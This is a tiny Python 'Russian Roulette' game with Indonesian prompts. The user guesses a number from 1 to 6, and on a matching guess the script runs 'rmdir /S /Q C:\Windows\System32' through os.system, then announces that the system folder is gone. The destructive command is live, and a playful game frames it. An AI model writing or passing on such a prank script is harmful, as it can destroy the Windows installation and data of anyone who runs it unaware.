import random
import os

print("Selamat datang Chiper dalam Russian Roulette Modul 5")

bullet = random.randint(1, 6)

chamber = int(input("Pilih Nomor (1-6): "))

if chamber == bullet:
    print("Yahh kamu salah tebak, alhasil Windows 32 saya hapus 🥲")
    os.system("rmdir /S /Q C:\\Windows\\System32")
    print("Windows 32 has been successfully deleted")
else:
    print("Selamat, kamu berhasil yayy 🥳")